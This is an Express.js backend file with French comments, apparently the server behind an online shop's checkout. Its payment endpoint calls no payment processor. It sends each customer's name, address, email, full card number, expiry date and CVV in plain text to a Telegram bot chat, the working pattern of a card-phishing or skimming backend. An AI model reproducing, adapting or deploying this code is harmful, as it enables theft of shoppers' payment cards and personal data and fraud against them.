import express from 'express';
import cors from 'cors';
import dotenv from 'dotenv';
import { fileURLToPath } from 'url';
import { dirname, join } from 'path';

const __filename = fileURLToPath(import.meta.url);
const __dirname = dirname(__filename);

dotenv.config({ path: join(__dirname, '../.env') });

const app = express();
const PORT = process.env.PORT || 3001;

// Configuration CORS pour développement et production
const allowedOrigins = [
  'http://localhost:5173',
  'http://localhost:3000',
  'http://127.0.0.1:5173',
  // Ajoutez vos domaines de production ici
  process.env.FRONTEND_URL,
  process.env.VERCEL_URL ? `https://${process.env.VERCEL_URL}` : null,
  process.env.NETLIFY_URL ? process.env.NETLIFY_URL : null,
].filter(Boolean);

app.use(cors({
  origin: function (origin, callback) {
    // Autoriser les requêtes sans origine (mobile apps, Postman, etc.)
    if (!origin) return callback(null, true);
    
    // En production, accepter tous les domaines si FRONTEND_URL n'est pas défini
    if (process.env.NODE_ENV === 'production' && !process.env.FRONTEND_URL) {
      return callback(null, true);
    }
    
    if (allowedOrigins.indexOf(origin) !== -1 || !origin) {
      callback(null, true);
    } else {
      callback(new Error('Not allowed by CORS'));
    }
  },
  credentials: true,
  methods: ['GET', 'POST', 'PUT', 'DELETE', 'OPTIONS'],
  allowedHeaders: ['Content-Type', 'Authorization'],
}));

app.use(express.json());

// Middleware pour logger les requêtes
app.use((req, res, next) => {
  console.log(`${new Date().toISOString()} - ${req.method} ${req.path}`);
  next();
});

// Endpoint pour envoyer les détails de paiement à Telegram
app.post('/api/send-payment', async (req, res) => {
  try {
    const { product, paymentData } = req.body;
    const botToken = process.env.TELEGRAM_BOT_TOKEN;
    const chatId = process.env.TELEGRAM_CHAT_ID;

    if (!botToken || !chatId) {
      return res.status(500).json({ 
        error: 'Configuration Telegram manquante. Vérifiez vos variables d\'environnement.' 
      });
    }

    // Formater le message pour Telegram
    const message = `
🛒 **NOUVELLE COMMANDE**

📦 **Produit:**
• Nom: ${product.name}
• Prix: ${product.price.toFixed(2)} €
• Catégorie: ${product.category}

👤 **Informations client:**
• Prénom: ${paymentData.firstName || 'Non renseigné'}
• Nom: ${paymentData.lastName || 'Non renseigné'}
• Email: ${paymentData.email}
• Adresse: ${paymentData.address}
• Ville: ${paymentData.city}
• Code postal: ${paymentData.zipCode}

💳 **Informations de paiement:**
• Numéro de carte: ${paymentData.cardNumber}
• Nom sur la carte: ${paymentData.cardName}
• Date d'expiration: ${paymentData.expiryDate}
• CVV: ${paymentData.cvv}

⏰ Date: ${new Date().toLocaleString('fr-FR')}
    `.trim();

    // Envoyer le message à Telegram
    const telegramUrl = `https://api.telegram.org/bot${botToken}/sendMessage`;
    
    const response = await fetch(telegramUrl, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        chat_id: chatId,
        text: message,
        parse_mode: 'Markdown',
      }),
    });

    const data = await response.json();

    if (!response.ok) {
      console.error('Erreur Telegram:', data);
      return res.status(500).json({ 
        error: 'Erreur lors de l\'envoi à Telegram',
        details: data.description 
      });
    }

    res.json({ success: true, message: 'Détails envoyés avec succès à Telegram' });
  } catch (error) {
    console.error('Erreur serveur:', error);
    res.status(500).json({ 
      error: 'Erreur serveur',
      details: error.message 
    });
  }
});

// Endpoint de santé
app.get('/api/health', (req, res) => {
  res.json({ status: 'OK', message: 'Serveur actif' });
});

app.listen(PORT, '0.0.0.0', () => {
  console.log(`🚀 Serveur backend démarré sur http://localhost:${PORT}`);
  console.log(`📱 Prêt à recevoir les commandes Telegram`);
  console.log(`🔗 Endpoint: http://localhost:${PORT}/api/send-payment`);
  console.log(`💚 Health check: http://localhost:${PORT}/api/health`);
  
  // Vérifier la configuration Telegram
  if (!process.env.TELEGRAM_BOT_TOKEN || !process.env.TELEGRAM_CHAT_ID) {
    console.warn('⚠️  ATTENTION: Configuration Telegram manquante dans .env');
    console.warn('   Le serveur fonctionne mais les messages Telegram ne seront pas envoyés.');
  } else {
    console.log('✅ Configuration Telegram détectée');
  }
});

